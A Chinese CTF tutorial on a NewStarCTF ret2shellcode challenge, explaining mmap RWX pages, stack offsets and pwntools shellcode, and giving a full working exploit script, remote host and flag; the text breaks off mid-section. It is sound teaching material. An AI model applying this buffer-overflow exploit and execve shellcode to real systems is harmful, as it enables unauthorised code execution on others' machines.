---
title: "Pwn 入门：NewStarCTF ret2shellcode——PIE + NX 之下，程序自己 mmap 的 RWX 页"
date: 2026-11-25 21:00:00
updated: 2026-11-25 21:00:00
categories:
  - CTF
  - Pwn
  - 栈溢出
tags:
  - Pwn
  - 栈溢出
  - ret2shellcode
  - shellcode
  - shellcraft
  - mmap
  - RWX
  - NX
  - PIE
  - pwntools
  - NewStarCTF
description: checksec 显示 Full RELRO、NX、PIE，看起来只能泄漏地址去打 ROP；但 main 里 mmap(0x233000, 0x1000, 7, 34, -1, 0) 亲手开了一块 RWX 页，还分两次 read：第一次把 48 字节 shellcode 写进去，第二次溢出 v4 覆盖返回地址。偏移是 0x30 + 8 而不是 0x28 + 8，因为 v4 后面还夹着 buf 指针。真正要讲清楚的是：PIE 为什么管不到匿名映射、NX 为什么拦不住 PROT_EXEC、没有 MAP_FIXED 的地址为什么还能稳定，以及两次 send 之间为什么必须 recvuntil 同步。
difficulty: 入门
topic: Pwn 入门
series: Pwn 入门
series_order: 9
guide:
  - id: recon
    heading: "先把程序看明白"
  - id: stack-offset
    heading: "偏移为什么是 0x30 + 8"
  - id: shellcode
    heading: "shellcode 到底是什么"
  - id: ret2shellcode
    heading: "写脚本"
  - id: mmap-rwx
    heading: "2. mmap 参数速查"
  - id: pie-nx
    heading: "3. 为什么 PIE 管不到 0x233000"
  - id: io-sync
    heading: "写 exp 前，先把两次输入捋清楚"
permalink: 2026/11/25/pwn-ctf-ret2shellcode/
---

{% note primary %}
**一分钟速览**

- **难度**：入门（在 ret2text 之后、ROP 之前；正好理解“程序自己开了个 RWX 页”是什么体验）
- **考点**：ret2shellcode、`mmap` 的 `prot` / `flags`、RWX 页、shellcode 生成、栈偏移、两次 `read` 的时序同步
- **保护**：Full RELRO、No Canary、NX enabled、PIE enabled、not stripped
- **漏洞**：`read(0, v4, 0x100)`，`v4` 只有 40 字节
- **两段输入**：第一次 `read` 把 shellcode 写进 `mmap` 出来的 `0x233000`；第二次 `read` 溢出 `v4`，覆盖返回地址
- **偏移**：`0x30 + 0x8 = 0x38`（不是 `0x28 + 8`，因为 `v4` 和 `rbp` 之间还夹着一个 `buf` 指针）
- **关键地址**：`buf = 0x233000`（`mmap` 的 hint，运行时验证）
- **利用链**：shellcode → `0x233000` → 覆盖返回地址为 `0x233000` → `main` 的 `ret` 跳过去执行
- **结果**：`execve("/bin/sh")` 拿到 shell，`cat /flag`
- **flag**：`CTF2{56bf4633-e6ef-43a5-b0ef-eb4cba7d6e50}`
- **思考题**：文中有 9 道，答案默认折叠，建议先自己想一遍
{% endnote %}

{% note info %}
**阅读说明**

- **前置知识**：栈溢出、返回地址、`read` / `puts`、pwntools 基本用法、`checksec`。如果还没做过 32 位 ret2text，建议先看 [not_the_same](/2026/11/14/pwn-ctf-not-the-same-3dsctf-2016/)。
- **工具**：`file`、`checksec`、IDA、`gdb` + pwndbg、pwntools
- **环境**：Linux（Kali / Ubuntu）。文中的靶场地址是当时的临时环境，现在多半已经失效，请换成自己的靶场或本地环境
- 本文所有操作仅用于**授权靶场和本地环境**，请勿对未授权的目标做任何测试
{% endnote %}

{% note default %}
**做题路线**

`file / checksec` → `IDA 看 main` → `读懂 mmap 的六个参数` → `发现两次 read` → `算偏移` → `生成 shellcode` → `确认 0x233000 可执行` → `写 exp` → `同步两次 send` → `拿 flag`
{% endnote %}

## 先把程序看明白

这道题和前面几道不太一样：前面是“程序里有后门”或者“程序里有 `system`”，这题是**程序亲手给你开了一块可写可执行的内存**，然后等你把代码塞进去。

先看文件类型和保护：

![file 和 checksec 的结果](image.png)

*图 1：64 位 PIE、动态链接、not stripped；保护是 Full RELRO / No Canary / NX / PIE*

`file` 的结果：

```text
pwn: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0,
BuildID[sha1]=..., not stripped
```

这里面最显眼的是 `pie executable`。PIE 意味着程序本身的代码段、数据段每次运行都会被加载到一个随机基址上。IDA 里看到的地址只是文件内偏移，运行时还要加上基址，所以**不能像 No PIE 那样直接把 `0x400000` 之类的地址写进 payload**。

然后看 `checksec`：

| 保护 | 结果 | 对我们的影响 |
| --- | --- | --- |
| RELRO | Full RELRO | GOT 在重定位后只读，GOT 劫持这条路基本堵死 |
| Canary | No canary found | 栈溢出不会检查，可以直接覆盖返回地址 |
| NX | enabled | 栈、堆默认不可执行；但 `mmap` 可以显式申请可执行内存 |
| PIE | enabled | 程序代码地址随机，不能写死程序里的地址 |
| Stripped | No | 函数名、符号表都在，IDA 里看得舒服 |

如果只看这张表，很容易得出一个结论：

> PIE 开了，NX 也开了，是不是只能去泄漏地址、打 ROP 了？

先别急。`checksec` 看的是**程序被加载时的默认保护**，它管不到程序自己后面做了什么。这道题的 `main` 里就有一行 `mmap`，亲自把一块内存设成了 `RWX`。

你可能会说：这算什么保护绕过？

严格来说，这不算“绕过”，这是**程序自己把门打开了**。我们要做的，只是找到这扇门，然后把 shellcode 送进去。

{% note think **思考 01｜`checksec` 显示 NX enabled、PIE enabled，为什么这题还能执行 shellcode？** %}
因为 NX 和 PIE 管的是不同的东西，而且都不是“全局禁止执行任意代码”。

- **NX** 是页表里的一个权限位。它默认让栈、堆这些区域不可执行，但 `mmap` 的 `prot` 参数可以显式带上 `PROT_EXEC`。这题 `prot = 7`，也就是 `RWX`，这一页就是可执行的。NX 拦的是“栈上的代码”，不是“所有不是代码段的代码”。
- **PIE** 随机化的是 **ELF 映像本身的加载基址**。`0x233000` 不是程序里的地址，而是程序调用 `mmap` 时**请求出来的一块匿名内存**。它不跟着 PIE 的基址走。

所以 PIE 和 NX 都还在，但它们的管辖范围刚好都不包括这块 `mmap` 页。`checksec` 没有骗你，只是它描述的是默认状态，不是程序运行时的全部状态。
{% endnote %}

## IDA 里看 main

用 IDA 打开，F5：

![IDA 里的 main](image-1.png)

*图 2：`v4[40]` 在 `rbp-0x30`，`buf` 指针在 `rbp-8`；两个 `read`，两个提示*

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
    _BYTE v4[40];   // [rsp+0h] [rbp-30h] BYREF
    void *buf;      // [rsp+28h] [rbp-8h]

    init(argc, argv, envp);
    buf = mmap((void *)0x233000, 0x1000uLL, 7, 34, -1, 0LL);
    puts("Hello my friend.Any gift for me?");
    read(0, buf, 0x100uLL);
    puts("Anything else?");
    read(0, v4, 0x100uLL);
    puts("Ok.See you!");
    return 0;
}
```

这段代码信息量很大，我们一条一条看。

`init` 一般是 `setvbuf` 之类的缓冲区初始化，和利用本身没关系，这里不展开。真正重要的是下面三件事：`mmap` 开了什么页、第一次 `read` 写什么、第二次 `read` 为什么能溢出。

### 第一行：mmap

```c
buf = mmap((void *)0x233000, 0x1000uLL, 7, 34, -1, 0LL);
```

`mmap` 的六个参数，正好对应 64 位调用约定的六个寄存器：

| 参数 | 值 | 含义 |
| --- | --- | --- |
| `addr` | `0x233000` | 想要的起始地址（注意：只是 hint，后面细说） |
| `length` | `0x1000` | 4 KB，正好一页 |
| `prot` | `7` | `PROT_READ + PROT_WRITE + PROT_EXEC`，也就是 **RWX** |
| `flags` | `34`（`0x22`） | `MAP_PRIVATE + MAP_ANONYMOUS` |
| `fd` | `-1` | 匿名映射，没有文件 |
| `offset` | `0` | 从文件偏移 0 开始（匿名映射用不上） |

重点看 **`prot = 7`**。

`7` 的二进制是 `111`，三位分别对应：

```text
1 1 1
│ │ └── PROT_EXEC  (4)  可执行
│ └──── PROT_WRITE (2)  可写
└────── PROT_READ  (1)  可读
```

也就是说，这块 4 KB 的内存**既能读、又能写、还能执行**。

这就解释了为什么 NX 开着也没关系：**NX 是“默认不给执行”，不是“禁止申请执行权限”**。程序自己用 `mmap` 申请了 `PROT_EXEC`，内核就给它一页可执行内存。

所以记住一句话：**ret2shellcode 的第一个前提，就是必须有一段可以运行的内存。** 这题的程序自己把前提准备好了。

再看 `flags = 34 = 0x22`：

```text
0x22 = MAP_PRIVATE (2) + MAP_ANONYMOUS (0x20)
```

- `MAP_PRIVATE`：私有映射，写时复制，不共享；
- `MAP_ANONYMOUS`：匿名映射，不关联任何文件，内容初始化为 0，所以 `fd` 必须是 `-1`。

这里**没有** `MAP_FIXED`（`0x10`）。这一点很关键。

{% note think **思考 02｜`mmap` 没有 `MAP_FIXED`，为什么 `0x233000` 还能稳定拿到？** %}
`mmap` 的 `addr` 参数在没有 `MAP_FIXED` 时只是**建议地址**：内核会尽量按这个地址分配，但不保证。

这题能稳定拿到，靠的是三个条件：

1. **页对齐**：`0x233000` 是 `0x1000` 的整数倍（`0x233000 = 0x233 × 0x1000`）；
2. **这段地址是空的**：正常 PIE 程序的代码、栈、libc 都不会落在这么低的匿名区；
3. **高于 `mmap_min_addr`**：这个值通常是 65536，`0x233000` 远高于它，不会被安全策略拒绝。

内核发现“你想要 `0x233000`，这块正好空着”，就直接给了。

但这不是语言层面的保证。如果程序在它之前映射了别的东西，或者内核决定换个地址，`buf` 就不是 `0x233000`，payload 里的返回地址也就错了。所以做题时最好在 gdb 里 `vmmap` 确认一次。

如果加了 `MAP_FIXED`，内核会强制使用这个地址，并覆盖掉该范围内已有的映射，更危险。出题人没用它，说明他相信这块地址是空的。
{% endnote %}

### 两次 read：两段输入

```c
puts("Hello my friend.Any gift for me?");
read(0, buf, 0x100uLL);        // 第一次：读到 mmap 页
puts("Anything else?");
read(0, v4, 0x100uLL);         // 第二次：读到栈上的 v4
puts("Ok.See you!");
return 0;
```

第一次 `read` 的目标是 `buf`，也就是 `mmap` 返回的那个指针，指向 `0x233000`。长度 `0x100`，也就是 256 字节。

第二次 `read` 的目标是 `v4`，一个**只有 40 字节**的栈数组，长度还是 `0x100`。

所以：

- 第一次 `read` 是**“存储器”**：我们把 shellcode 放进去；
- 第二次 `read` 是**“控制器”**：我们用它溢出 `v4`，覆盖 `main` 的返回地址。

两段输入，各司其职。

### 看反汇编确认参数

![main 的反汇编](image-2.png)

*图 3：六个 `mov` 对应 `mmap` 的六个参数，随后是两次 `read`*

```text
mov edi, 0x233000        ; addr
mov esi, 0x1000          ; length
mov edx, 0x7             ; prot = RWX
mov ecx, 0x22            ; flags = MAP_PRIVATE + MAP_ANONYMOUS
mov r8d, 0xffffffff      ; fd = -1
mov r9d, 0x0             ; offset = 0
call mmap@plt
mov [rbp-8], rax         ; buf = 返回值
```

后面两次 `read` 的取地址方式很值得对比：

```text
; 第一次 read，目标是 buf
mov rax, [rbp-8]         ; 取出 buf 指针的值
mov edx, 0x100
mov rsi, rax             ; rsi = buf
mov edi, 0
call read@plt

; 第二次 read，目标是 v4
lea rax, [rbp-0x30]      ; 直接取 v4 的地址
mov edx, 0x100
mov rsi, rax             ; rsi = &v4
mov edi, 0
call read@plt
```

第一次是 `mov rax, [rbp-8]`，第二次是 `lea rax, [rbp-0x30]`。这不是编译器随便写的，而是 C 语言里**“指针变量”和“数组”**的区别在汇编里的样子。

{% note think **思考 03｜第一次 `read` 用 `mov rax, [rbp-8]`，第二次用 `lea rax, [rbp-0x30]`，这个区别说明了什么？** %}
`buf` 是一个**指针变量**，它本身存在 `rbp-8`，里面装的是 `mmap` 返回的地址。所以要先 `mov rax, [rbp-8]`，把指针的**值**取出来，才是要写的目标地址。

`v4` 是一个**数组**，数组名在表达式里会退化成首元素地址。编译器不需要先存一个指针，直接 `lea rax, [rbp-0x30]` 算出它的地址就行。

这也顺便告诉我们两件事：

- `buf` 指向的是别处（`0x233000` 那一页），不是栈；
- `v4` 就在栈上，范围是 `rbp-0x30` 到 `rbp`。

后面算偏移时，这个布局就是关键。
{% endnote %}

## 偏移为什么是 0x30 + 8

现在来看 `v4` 和 `buf` 的位置：

```c
_BYTE v4[40];   // [rsp+0h] [rbp-30h]
void *buf;      // [rsp+28h] [rbp-8h]
```

画一下栈：

```text
高地址
+------------------------------+  <- rbp + 8
| 返回地址                      |  <- 覆盖成 0x233000
+------------------------------+  <- rbp
| 保存的 rbp（8 字节）          |  <- 'A' * 8
+------------------------------+  <- rbp - 0x8
| buf 指针（8 字节）            |  <- 'A' * 8（被覆盖也没事）
+------------------------------+  <- rbp - 0x30
| v4[40]                       |  <- 'A' * 40
| ...                          |
+------------------------------+  <- rbp - 0x30
低地址
```

从 `v4` 的起点 `rbp-0x30` 到返回地址，要经过：

```text
0x28 字节（v4[40]）
+ 8 字节（buf 指针）
+ 8 字节（保存的 rbp）
= 0x38 字节
```

所以偏移是：

```python
offset = 0x30 + 0x8   # 0x38
```

注意这里不是 `0x28 + 8`。`0x28` 只是 `v4` 自己的大小，但 `v4` 后面还夹着一个 8 字节的 `buf` 指针，编译器把 `buf` 放在了 `rbp-8`。从 `v4` 起点算到 `rbp`，是 `0x30`；再加 8 字节的保存 `rbp`，才是返回地址。

{% note think **思考 04｜`v4` 明明只有 40 字节，为什么偏移是 `0x30 + 8`，而不是 `0x28 + 8`？** %}
因为 `0x28` 只是 `v4` 自己占的范围：`rbp-0x30` 到 `rbp-0x8`。

紧接着 `rbp-0x8` 到 `rbp` 这 8 个字节，是 `buf` 指针。编译器为了布局方便，把 `buf` 塞在了 `v4` 和保存的 `rbp` 之间。

所以从 `v4` 起点到保存的 `rbp`：

```text
0x28（v4）+ 0x8（buf 指针）= 0x30
```

再跳过保存的 `rbp` 8 字节，才是返回地址：

```text
0x30 + 0x8 = 0x38
```

如果你按 `0x28 + 8 = 0x30` 算，返回地址会**少覆盖 8 字节**，实际写到的是 `buf` 指针和保存的 `rbp`，`ret` 时跳到一个全是 `0x41` 的地址，直接崩。
{% endnote %}

{% note think **思考 05｜把 `buf` 指针覆盖成 `'A' * 8`，程序不会崩吗？** %}
不会，因为 `buf` 在被覆盖之后**已经不再被使用了**。

程序对 `buf` 的使用只有两次：

1. `mmap` 的返回值存进 `buf`；
2. 第一次 `read(0, buf, 0x100)` 把 `buf` 当目标地址。

第二次 `read` 之后，程序只执行 `puts("Ok.See you!")` 和 `return 0`，再也没碰过 `buf`。所以把 `[rbp-8]` 写成 `0x4141414141414141` 没有影响。

这也是 pwn 里常见的一个判断：**溢出会覆盖很多变量，但只有“溢出之后还会被使用”的变量才需要小心。** 这题 `buf` 不在这个名单里，所以可以放心用 `'A'` 填过去。
{% endnote %}

## shellcode 到底是什么

现在方向已经很清楚了：

1. 第一次 `read` 把一段代码写进 `0x233000`；
2. 第二次 `read` 覆盖返回地址，让 `main` 的 `ret` 跳到 `0x233000`。

剩下的问题只有一个：**写进去的这段代码是什么？**

答案是 **shellcode**。

### 一句话定义

shellcode 是一段**位置无关的机器码**，被程序执行之后，通常会给攻击者一个 shell。最经典的行为就是：

```c
execve("/bin/sh", ["/bin/sh", NULL], NULL);
```

名字叫 shellcode，但它不一定只能拿 shell。任何“执行后能达到目的”的机器码都算，比如：

- `execve("/bin/sh", ...)`：拿交互式 shell；
- `execve("/bin/cat", ["cat", "/flag"], ...)`：直接读 flag；
- 反向连接、下载执行、`exit(0)` 等等。

这题用最经典的 `execve("/bin/sh")`。

### 为什么它在这题特别合适

前面几道题我们都在想办法调用程序里**已有**的函数：后门、`system@plt`、libc 里的 `system`。

shellcode 不一样，它**不依赖程序里的任何符号**：

- 不需要知道 `system` 在哪；
- 不需要知道 libc 版本；
- 不需要 GOT / PLT；
- 不需要 PIE 基址。

它只做一件事：把参数放进寄存器，然后 `syscall`。内核负责执行 `execve`。

所以 PIE 和 Full RELRO 在这题里都很尴尬：它们保护的是程序里的地址和 GOT，但 shellcode 根本不碰这些。

{% note think **思考 06｜既然程序是 PIE、Full RELRO，为什么不用 `system@plt`？** %}
三个原因：

1. **PIE 让程序基址随机**，`system@plt` 的运行时地址 = 基址 + 固定偏移。我们不知道基址，写死会跳错。
2. **就算拿到基址，还需要参数**：一个 `/bin/sh` 字符串，外加一个能把地址放进 `RDI` 的 gadget。程序里不一定有现成的。
3. **Full RELRO 让 GOT 只读**，GOT 劫持也走不通。

而 shellcode 完全绕开这些：它不调用程序里的任何函数，只依赖内核的 `syscall`。这也是 ret2shellcode 在“有 RWX 页”时最省事的原因。

如果这题没有 `mmap`，PIE + NX + Full RELRO 的组合就会逼你走 ret2libc：先泄漏一个 libc 地址，再算 `system` 和 `/bin/sh`，最后 ROP。那是下一阶段的内容。
{% endnote %}

### 怎么生成

自己手写汇编再转机器码当然可以，但没必要。pwntools 提供了 `shellcraft`：

```python
from pwn import *

context(arch='amd64', os='linux')

shellcode = asm(shellcraft.sh())
```

两句话拆开看：

- `shellcraft.sh()`：生成“拿 shell”的**汇编代码**；
- `asm(...)`：把汇编代码翻译成**机器码**。

`context(arch='amd64', os='linux')` 不能省。`shellcraft` 会根据 `arch` 和 `os` 选择对应的模板；如果不设置，pwntools 可能按 32 位生成，把 32 位的 shellcode 丢到 64 位程序里执行，结果就是一堆非法指令。

除了 `sh()`，`shellcraft` 还有不少现成模板：

```python
shellcraft.execve('/bin/sh', 0, 0)   # 指定 execve
shellcraft.cat('/flag')              # cat 一个文件
shellcraft.open('/flag')             # open 文件
```

这题用 `shellcraft.sh()` 就够了。

### 生成的汇编长什么样

把 `shellcraft.sh()` 打印出来，能看到它到底在干什么：

```python
print(shellcraft.sh())
```

![shellcraft.sh() 生成的汇编](image-3.png)

*图 4：`shellcraft.sh()` 生成的 64 位汇编，核心是构造 `execve` 的三个参数*

整理一下，大致是这样：

```asm
/* execve(path='/bin///sh', argv=['sh'], envp=0) */

/* 1. 把 "/bin///sh\0" 压栈，rdi 指向它 */
push 0x68
mov rax, 0x732f2f2f6e69622f
push rax
mov rdi, rsp

/* 2. 构造 argv = ["sh", NULL] */
push 0x1010101 ^ 0x6873
xor dword ptr [rsp], 0x1010101
xor esi, esi
push rsi
push 8
pop rsi
add rsi, rsp
push rsi
mov rsi, rsp

/* 3. envp = NULL */
xor edx, edx

/* 4. execve(59) */
push 59
pop rax
syscall
```

我们一段一段拆。

#### 第一段：构造字符串 `/bin///sh`

```asm
push 0x68
mov rax, 0x732f2f2f6e69622f
push rax
mov rdi, rsp
```

`0x732f2f2f6e69622f` 按小端序拆开是：

```text
2f 62 69 6e 2f 2f 2f 73
 /  b  i  n  /  /  /  s
```

也就是 `/bin///s`。前面先 `push 0x68`，把 `h` 放在更高的地址，最后栈上从低到高就是：

```text
/ b i n / / / s h \0
```

`rdi = rsp`，正好指向字符串开头。

为什么中间多打了几个 `/`？因为 `mov rax, imm64` 一次只能塞 8 个字节，`/bin/sh` 只有 7 个字符加一个 `\0`，凑不满；多出来的 `/` 在 Linux 路径解析里会被折叠，`/bin///sh` 和 `/bin/sh` 是同一个文件。

#### 第二段：构造 `argv`

```asm
push 0x1010101 ^ 0x6873
xor dword ptr [rsp], 0x1010101
```

这两句是在**不出现 `0x00` 的前提下**构造 `"sh\0"`。

`0x1010101 ^ 0x6873 = 0x01016972`，压栈后是 `72 69 01 01`；再和 `0x01010101` 异或：

```text
72 ^ 01 = 73  's'
69 ^ 01 = 68  'h'
01 ^ 01 = 00
01 ^ 01 = 00
```

得到 `"sh\0\0"`。这样做的目的只有一个：**避免机器码里出现 `0x00`**。

后面的：

```asm
xor esi, esi
push rsi        ; argv[1] = NULL
push 8
pop rsi
add rsi, rsp    ; rsi 指向 "sh\0"
push rsi        ; 把 "sh" 的地址压栈
mov rsi, rsp    ; rsi = argv
```

最后 `rsi` 指向一个数组：

```text
argv[0] = 指向 "sh\0" 的指针
argv[1] = NULL
```

#### 第三段：`envp = NULL`，然后 `syscall`

```asm
xor edx, edx    ; envp = NULL
push 59
pop rax         ; rax = 59，execve 的系统调用号
syscall
```

x86-64 的 `execve` 调用约定：

| 寄存器 | 内容 |
| --- | --- |
| `rax` | `59`（系统调用号） |
| `rdi` | 可执行文件路径 `/bin///sh` |
| `rsi` | `argv` 数组 |
| `rdx` | `envp`，这里是 `NULL` |

`syscall` 一执行，内核就把当前进程替换成 `/bin/sh`。原来的程序、栈、返回地址，全都不重要了。

{% note think **思考 07｜shellcode 里为什么一个 `0x00` 都没有？明明这题用的是 `read`，二进制安全。** %}
因为 `shellcraft` 默认生成的是 **null-free shellcode**，这是一个历史习惯，也是一个好习惯。

早期的栈溢出大量使用 `strcpy`、`gets`、`scanf("%s")` 这类**字符串函数**，它们遇到 `\x00` 就停下。如果 shellcode 里出现空字节，写进去的代码会被截断，执行到一半就崩。

所以 `shellcraft` 会用各种技巧避开空字节，比如这里的异或：

```asm
push 0x1010101 ^ 0x6873
xor dword ptr [rsp], 0x01010101
```

如果直接 `push 0x006873`，机器码里就会带 `0x00`。先压一个“异或过的值”，再在栈上异或回来，就能既得到 `"sh"`，又不让空字节出现在代码里。

这题的 `read` 是二进制安全的，空字节其实也能写进去。但用默认的 null-free shellcode 不会有任何坏处，换个入口也照样能用。
{% endnote %}

{% note think **思考 08｜shellcode 最后是 `syscall`，没有 `ret`，执行完怎么“回来”？** %}
不需要回来。

`execve("/bin/sh", ...)` 成功时，内核会用 `/bin/sh` **替换掉当前进程的整个映像**。也就是说，`syscall` 之后，执行的已经不是原来那个程序了，栈、代码段、返回地址全被换掉。

对原来的程序来说，这个 `syscall` **永远不会返回**。所以 shellcode 不需要 `ret`，也不需要保存/恢复任何寄存器。

如果 `execve` 失败（比如 `/bin/sh` 不存在），`syscall` 会返回一个负的错误码，然后 CPU 继续往下执行——但这时候后面是 `mmap` 页里的 0，马上就会崩。所以 shellcode 的正确性依赖于 `execve` 成功。

如果你想写一段“执行完还能回来”的 shellcode，那就得自己加 `exit` 或者 `ret`，并且保证栈没被破坏。这题不需要。
{% endnote %}

## 写 exp 前，先把两次输入捋清楚

现在我们知道要做什么了：

```text
第一次 read  →  发送 shellcode，落到 0x233000
第二次 read  →  发送 padding + p64(0x233000)，覆盖返回地址
main 返回    →  ret 跳到 0x233000，执行 shellcode
```

看起来很简单，但这里有一个非常容易踩的坑：**两次 `send` 之间必须同步**。

### 为什么不能一口气发完

先明确一件事：`read(0, buf, 0x100)` 的 `0x100` 是**最多读多少**，不是“必须读满 0x100”。

在 socket 上，`read` 的行为是：

- 只要内核缓冲区里有数据，就返回已经读到的字节数；
- 不会等到凑满 `0x100` 才返回。

现在假设你把 shellcode 和 payload 一口气发过去：

```python
io.send(shellcode + payload)   # 错误示范
```

TCP 是**字节流**，没有“消息边界”。这两段数据很可能被合并成一个包，或者至少同时躺在内核缓冲区里。

这时程序执行到第一次 `read`，它会**把能读到的都读走**，最多 `0x100` 字节。shellcode 只有 48 字节，payload 是 64 字节，加起来 112 字节，小于 `0x100`——于是第一次 `read` 会把 **shellcode 和 payload 全部吞进 `buf`**。

然后程序打印 `Anything else?`，执行第二次 `read`。但数据已经被第一次读光了，第二次 `read` 只能干等。

结果就是：**程序卡住，exp 超时**。

### 正确的时序

第一次 `read` 返回之后，程序才会打印 `Anything else?`。所以这句话本身就是一个天然的同步点：

```python
io.recvuntil(b'Hello my friend.Any gift for me?\n')
io.send(shellcode)

io.recvuntil(b'Anything else?\n')   # ← 等到第一次 read 已经结束
io.sendline(payload)
```

时间线：

```text
程序：puts("Hello my friend...")   ──→  你 recvuntil
程序：read #1                      ←──  你 send(shellcode)
程序：puts("Anything else?")       ──→  你 recvuntil   ← 同步点
程序：read #2                      ←──  你 sendline(payload)
程序：puts("Ok.See you!")
程序：ret → 0x233000
```

`recvuntil(b'Anything else?\n')` 能返回，说明：

1. 第一次 `read` 已经返回了；
2. 程序已经走到第二次 `read` 前面。

这时候再发 payload，就不会被第一次 `read` 吃掉。

第一个 `recvuntil` 其实不是严格必须的——数据先到 socket 缓冲区，`read` 照样能读到。但加上它有两个好处：确认程序已经启动、把提示从缓冲区里清掉，后面的收发对照起来更干净。

{% note think **思考 09｜两次 `send` 之间不加 `recvuntil`，一定会失败吗？** %}
不一定“每次”都失败，但**不可靠**，而且失败时的现象很迷惑。

关键在 TCP 的字节流特性：两次 `send` 的数据可能被合并、可能分开发送、也可能在接收端被一次 `read` 全部取走。第一次 `read` 的上限是 `0x100`，而 `shellcode + payload` 只有 112 字节，完全在它的胃口之内。

- 如果两次数据被操作系统分成了两个包，并且程序在第二个包到达之前已经执行完第一次 `read`，那可能侥幸成功；
- 如果两个包几乎同时到达，第一次 `read` 就会把 payload 的开头一起读走，第二次 `read` 等不到数据，exp 卡死。

所以正确的写法不是“赌它成功”，而是**用程序自己的输出做同步**。`puts("Anything else?")` 是第一次 `read` 之后才执行的，它就是最可靠的屏障。

这也是 pwn 里一个通用的习惯：**能 `recvuntil` 就 `recvuntil`，不要靠 `sleep` 赌时序。**
{% endnote %}

## 写脚本

地址和偏移都齐了，写 exp：

```python
from pwn import *

context(arch='amd64', os='linux', log_level='debug')

HOST = '5a76fee0d2459f214c6d3850.tcp-ctf2.dasctf.com'
PORT = 9999

offset = 0x30 + 0x8      # v4 → 保存的 rbp → 返回地址
buf_addr = 0x233000      # mmap 请求的地址

shellcode = asm(shellcraft.sh())

# io = process('./pwn')                       # 本地调试用
io = remote(HOST, PORT, ssl=True, sni=HOST)   # 远程靶场

# 第一次 read：把 shellcode 写进 RWX 页
io.recvuntil(b'Hello my friend.Any gift for me?\n')
io.send(shellcode)

# 第二次 read：溢出 v4，覆盖返回地址
io.recvuntil(b'Anything else?\n')
payload = b'a' * offset + p64(buf_addr)
io.sendline(payload)

io.interactive()
```

几个细节：

- `context(arch='amd64', os='linux')` 必须在 `shellcraft.sh()` 之前设置，否则可能生成 32 位 shellcode；
- `log_level='debug'` 会把收发的十六进制打出来，方便对照；
- `offset = 0x30 + 0x8`，正好填满 `v4`、`buf` 指针和保存的 `rbp`；
- `p64(buf_addr)` 把 `0x233000` 打包成 8 字节小端序，`ret` 会跳到这个地址；
- 第一次用 `send` 而不是 `sendline`：`read` 是二进制安全的，shellcode 不需要换行；就算用 `sendline`，多出来的 `\n` 也只是落在 shellcode 后面，不影响执行；
- 第二次用 `sendline`：多出来的 `\n` 落在返回地址之后，也在链子外面；
- `ssl=True, sni=HOST` 是因为这个平台把服务包在 TLS 里；如果是普通 TCP，直接 `remote(HOST, PORT)` 就行。

如果你想在本地先跑一遍，把 `remote` 换成 `process('./pwn')`。本地跑的时候可以配合 gdb 看 `0x233000` 那一页到底有没有被映射、权限是不是 `rwx`。

### 发送的字节长什么样

`context.log_level='debug'` 会把发送内容打出来。第二次发送的 payload 是：

```text
0x00 - 0x37：61 61 61 ...      56 字节 'a'
0x38 - 0x3f：00 30 23 00 00 00 00 00    p64(0x233000)
```

`0x38` 就是十进制的 56，正好是 `0x30 + 8`。

`p64(0x233000)` 的字节是 `00 30 23 00 00 00 00 00`，里面有 6 个 `0x00`。这没关系，因为 `read` 是二进制安全的，不会在空字节处停下。

## 跑一下

```bash
python3 pwn0.py
```

![运行结果](image-4.png)

*图 5：拿到 shell 后 `ls` 看到 `flag`，`cat /flag` 得到 flag*

进去之后：

```text
$ ls
bin
dev
flag
lib
lib32
lib64
libx32
pwn

$ cat /flag
CTF2{56bf4633-e6ef-43a5-b0ef-eb4cba7d6e50}
```

`ls` 里有 `flag`，直接读就行。有些题会把 flag 放在 `/home/ctf/flag` 之类的路径，`ls` 看不到，那就：

```bash
find / -name 'flag*' 2>/dev/null
```

## 知识点补充

### 1. ret2shellcode 和前面几种技术的关系

| 技术 | 前提 | 代码从哪来 | 这题为什么不用 |
| --- | --- | --- | --- |
| ret2text | 程序里有现成后门 | 程序自带 | 没有后门 |
| ret2shellcode | 有可写可执行内存 | 我们输入的机器码 | 这题就是 |
| ret2plt | 程序导入过目标函数，地址固定 | 程序 + libc | PIE 开了，PLT 地址不固定 |
| ret2libc / ROP | 能泄漏 libc，或有足够 gadget | 程序 + libc | 不需要，shellcode 更直接 |

这几项不是互相替代的关系，而是**看程序给了什么条件**：

- 有后门 → ret2text；
- 有 RWX 页 → ret2shellcode；
- 有固定 PLT → ret2plt；
- 什么都没有但有泄漏 → ret2libc / ROP。

这题的条件太舒服了：程序亲手 `mmap` 了一块 RWX，还把地址写死在代码里，几乎是白给。

### 2. `mmap` 参数速查

`prot` 的位：

| 值 | 含义 |
| --- | --- |
| `1` | `PROT_READ` 可读 |
| `2` | `PROT_WRITE` 可写 |
| `4` | `PROT_EXEC` 可执行 |
| `7` | `RWX`，三个都有 |

`flags` 常见位：

| 值 | 含义 |
| --- | --- |
| `0x02` | `MAP_PRIVATE` 私有映射 |
| `0x10` | `MAP_FIXED` 强制使用给定地址 |
| `0x20` | `MAP_ANONYMOUS` 匿名映射 |
| `0x22` | `MAP_PRIVATE + MAP_ANONYMOUS`，这题的组合 |

`mmap` 失败时返回 `MAP_FAILED`，也就是 `(void *)-1`，不是 `NULL`。这题的程序没有检查返回值；如果映射失败，`buf = -1`，第一次 `read` 会失败，后面就全错了。实际运行时它是成功的。

### 3. 为什么 PIE 管不到 `0x233000`

PIE 的随机化对象是 **ELF 映像的加载基址**，包括代码段、数据段、GOT 这些。

`0x233000` 是程序自己调用 `mmap` 请求的一块**匿名内存**，和 ELF 映像没有关系。它不在 PIE 的随机化范围里。

不过这里还有一个细节：`mmap` 的第一个参数在**没有 `MAP_FIXED`** 时只是建议地址。内核会先尝试在这个地址附近分配；如果这块区域空闲，就照办；如果不空闲，就换个地方。这题能稳定拿到 `0x233000`，是因为它页对齐、地址低、区域空闲，并且高于 `mmap_min_addr`。详细的分析见上面思考 02。

所以这题才能把 `0x233000` 写死。换成别的程序、别的环境，最好先在 gdb 里确认一下。

### 4. 怎么验证 `0x233000` 真的可执行

本地调试时，在 `main` 里 `mmap` 之后下个断点，或者直接走到 `read` 之前：

```bash
gdb ./pwn
pwndbg> start
pwndbg> vmmap
```

在输出里找 `0x233000`：

```text
0x233000  0x234000  0x1000  0x0  rwx  [anon]
```

`rwx` 三个字母都在，说明这一页确实可读、可写、可执行。

也可以直接看 `buf` 的值：

```text
